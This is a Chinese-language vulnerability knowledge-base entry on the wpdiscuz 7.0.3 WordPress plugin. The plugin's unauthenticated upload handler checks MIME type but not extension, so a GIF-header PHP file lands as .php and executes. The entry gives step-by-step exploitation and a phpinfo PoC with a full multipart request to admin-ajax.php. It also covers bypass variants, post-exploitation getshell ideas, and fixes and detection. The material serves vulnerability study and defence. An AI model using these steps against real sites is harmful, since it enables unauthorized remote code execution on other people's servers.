---
id: web-generic-file-upload-wordpress-wpdiscuz-wmuuploadfiles-mime-only-php
title: WordPress wpdiscuz 7.0.3 前台任意文件上传：wmuUploadFiles 只校验 MIME 不校验后缀，GIF 头+PHP 代码落盘为 .php 直接 RCE
type: scenario
domain: web
path: web/generic/file-upload
technique: wordpress-wpdiscuz-mu-upload-mime-only-extension-unchecked
tags:
- wordpress
- plugin
- file-upload
- mime-check
- extension-bypass
- unauthenticated
- rce
- php
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V985
  verified_at: '2026-11-21T01:11:43+08:00'
  notes: 已对照原文核对：wp_ajax_nopriv_wmuUploadFiles 未授权入口（截图06调试器显示 tag=wp_ajax_nopriv_wmuUploadFiles）、getMimeType 以 mime_content_type 按内容判定、isAllowedFileType 只查 MIME、uploadSingleFile 保留原扩展名并以 原文件名-时间戳.后缀 落盘、7.0.5 改为扩展名与 MIME 匹配，均与原文代码一致；截图02 Burp 请求 action=wmuUploadFiles、filename=1.php、内容 GIF89a<?php phpinfo(); ?>，响应回显 .../uploads/2020/08/1-1598075857.9448.php；截图03 访问该 URL 显示 phpinfo（PHP 7.3.4），证明可直接 RCE。原文未给 CVE 编号，cve 留空；版本仅 7.0.3 测试、7.0.5 修复，非明确影响区间，affected_versions 为空。与 WP-DownloadManager/WPCargo 等插件上传卡入口与校验逻辑不同，判 new。未在真实目标复测。2026-11-21 依另一篇同漏洞文章补充版本指纹检测：页面 style.css?ver= 与前端 wmuSecurity nonce 可辅助识别插件及版本。
url: /docs/web/generic/file-upload/web-generic-file-upload-wordpress-wpdiscuz-wmuuploadfiles-mime-only-php/
draft: false
kb_aliases:
- wpdiscuz 任意文件上传
- wmuUploadFiles 上传
- wp_ajax_nopriv_wmuUploadFiles
- GIF 头 PHP 文件上传
- wpdiscuz 7.0.3 RCE
---

## 一句话结论

WordPress 插件 wpdiscuz 7.0.3 把上传功能注册为 `wp_ajax_nopriv_wmuUploadFiles`（未登录也可调用）；`WpdiscuzHelperUpload::uploadFiles()` 只用 `mime_content_type()` 按文件内容识别 MIME、并检查 MIME 是否在允许列表，**从不校验文件扩展名**，随后 `uploadSingleFile()` 保留原扩展名写入 `wp-content/uploads/`。因此上传一个内容为 GIF 文件头 + PHP 代码、文件名为 `1.php` 的文件会被识别为 `image/gif` 并通过检查，最终保存为 `1-<时间戳>.php`，访问回显的 URL 即执行 PHP（原文成功拿到 `.../uploads/2020/08/1-1598075857.9448.php`）。7.0.5 起 `isAllowedFileType` 改为同时校验扩展名与 MIME 的对应关系。

## 原理

- **未授权 AJAX 入口**：插件注册了 `wp_ajax_nopriv_wmuUploadFiles`，WordPress 的 `admin-ajax.php` 对未登录用户也会分发到该钩子；请求里的 `action=wmuUploadFiles` 即可进入上传处理，无需任何账号。
- **只查 MIME，不查后缀**：`getMimeType($file,$extension)` 优先用 `mime_content_type($file["tmp_name"])`（或 finfo）按**文件内容**识别类型；`uploadFiles()` 从文件名取出 `$extension`（如 `php`）但只用于判断“扩展名是否为空”，真正的安全检查是 `isAllowedFileType($mimeType)`——只判断 MIME 是否在 `wmuMimeTypes` 数组里。GIF 文件头足以让内容识别为 `image/gif`，MIME 检查通过后扩展名 `php` 没有被任何逻辑拦截。
- **落盘保留原后缀**：`uploadSingleFile()` 中 `$ext = strtolower(pathinfo($fName)["extension"])`，最终 `$cleanFileName = $sanitizedName . "-" . $currentTime . "." . $ext;`，再 `move_uploaded_file()` 写入上传目录。文件名清洗只处理基础名，不会改写或丢弃 `.php` 后缀。
- **为什么能执行**：WordPress 默认把上传目录放在 Web 根下，Apache/nginx+PHP 配置通常允许 `wp-content/uploads/` 下 `.php` 被解析（未额外加固时）；上传文件路径在响应中回显，直接访问即由 PHP 解释执行。
- **修复差异**：7.0.5 的 `isAllowedFileType($mimeType,$extension)` 遍历 `mimeTypes` 映射，要求扩展名与允许的 MIME 列表匹配（`$ext === $extension` 且 MIME 属于该扩展名的允许集合），从而阻止“GIF 内容 + .php 后缀”的组合。
- **根因**：安全检查只基于可伪造的内容特征（文件头/MIME），没有把“声明的扩展名”和“识别出的类型”绑定，也没有对上传文件做重编码/改名；上传目录可执行进一步放大为 RCE。

## 触发条件

- 目标 WordPress 安装并启用了存在漏洞的 wpdiscuz（原文复现 7.0.3；7.0.5 起有扩展名-MIME 匹配修复）。
- 评论区的媒体上传功能对访客开放（插件默认允许未登录用户在评论中上传图片/附件，具体取决于插件设置）。
- `wp-content/uploads/` 位于 Web 可访问路径且该目录下 PHP 可被解析（未通过服务器配置禁止执行）。
- 攻击者能构造 multipart 上传请求（无需账号）；上传接口未做 CSRF/验证码等额外拦截。
- 文件内容需要能通过 MIME 识别（加 GIF89a 头即可），文件扩展名保留为 `.php`。

## 利用步骤

1. 确认目标使用 WordPress 且启用了 wpdiscuz，版本 ≤ 7.0.3（`/wp-content/plugins/wpdiscuz/readme.txt` 或插件资源可读）。
2. 打开任意文章的评论区，触发评论媒体上传（未登录状态）。
3. 构造文件 `1.php`：内容以 GIF 文件头开头，后接 PHP 代码（如 `GIF89a<?php phpinfo();?>`）。
4. 通过评论上传表单（或直接向 `wp-admin/admin-ajax.php` 发送 `action=wmuUploadFiles` 的 multipart 请求，字段名以插件前端表单为准）上传该文件。
5. 响应回显上传后的 URL（形如 `http://target/wp-content/uploads/YYYY/MM/1-<时间戳>.php`）。
6. 访问该 URL，PHP 代码执行；用 phpinfo/无害命令验证，授权测试后删除文件。

## PoC

上传文件内容（GIF 头 + PHP）：

```text
GIF89a<?php phpinfo(); ?>
```

文件名保持 `1.php`。上传后回显路径示例（原文）：

```text
http://127.0.0.1/wordpress/wp-content/uploads/2020/08/1-1598075857.9448.php
```

请求入口（字段名以目标插件表单为准，核心是 action）：

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="action"

wmuUploadFiles
------x
Content-Disposition: form-data; name="<文件字段名>"; filename="1.php"
Content-Type: image/gif

GIF89a<?php phpinfo(); ?>
------x--
```

说明：原文在 Windows phpstudy + WordPress 环境实测上传成功并在响应中回显 URL；未在真实目标复跑。

## 变体与关联

- **MIME 伪造变体**：任何能通过 `mime_content_type`/finfo 的内容头都可替代 GIF（如 `GIF89a`、`\xFF\xD8\xFF` JPEG 头、PNG 头）；若目标额外检查 `getimagesize`，需构造真正的图片马再配合解析漏洞。
- **文件名变体**：利用多后缀（`1.php.jpg` 是否被解析取决于服务器配置）、大小写、空格/点截断等；本漏洞的核心是插件不校验后缀，服务器是否解析 `.php` 决定最终能否 RCE。
- **同类插件问题**：WordPress 插件上传点常见“只查 MIME/只查后缀”的单边校验，关联 `[[web-generic-file-upload-wordpress-misc-allow-php-extension-upload]]`、`[[web-generic-file-upload-multi-suffix-php-htaccess-right-strip]]` 等。
- **后利用**：上传目录可执行时直接 getshell；若禁止执行，可结合 `.htaccess`（Apache）或其它解析配置，参考 `[[web-generic-file-upload-htaccess-handler-override]]`。
- **修复绕过思路**：7.0.5 的扩展名-MIME 匹配只允许图片扩展名，但仍可尝试图片马 + 包含点/解析漏洞；若服务器对上传目录禁执行，则需其它链。

## 检测与防御

- **修复**：升级 wpdiscuz 到 ≥7.0.5（含扩展名-MIME 匹配修复）或停用插件；关注插件官方安全公告。
- **配置**：禁止 `wp-content/uploads/` 执行 PHP（Apache: `php_admin_flag engine off`/`RemoveHandler`；nginx: location 匹配上传目录返回 403/不转 FastCGI）；上传目录独立域名/对象存储。
- **权限**：评论上传仅对登录用户开放或加验证码/风控；限制上传类型与大小，服务端对图片做重编码（丢弃原始扩展名与多余内容）。
- **检测**：`wp-content/uploads/` 出现 `.php`/`.phtml` 等脚本文件；`admin-ajax.php` 的 `action=wmuUploadFiles` 请求来自未登录会话且 filename 含脚本后缀；上传文件的 MIME 声明与内容/扩展名不一致；访问上传目录下脚本文件的 200 响应。
- **版本指纹**：页面引用的 `wpdiscuz/.../style.css?ver=` 与前端局部变量 `wmuSecurity` nonce 可辅助确认插件存在及版本，便于在触发上传前做资产排查。
- **加固**：文件完整性监控与恶意文件扫描；WAF 拦截 multipart 中脚本后缀与 GIF 头 + `<?php` 组合；最小化插件数量并及时更新。
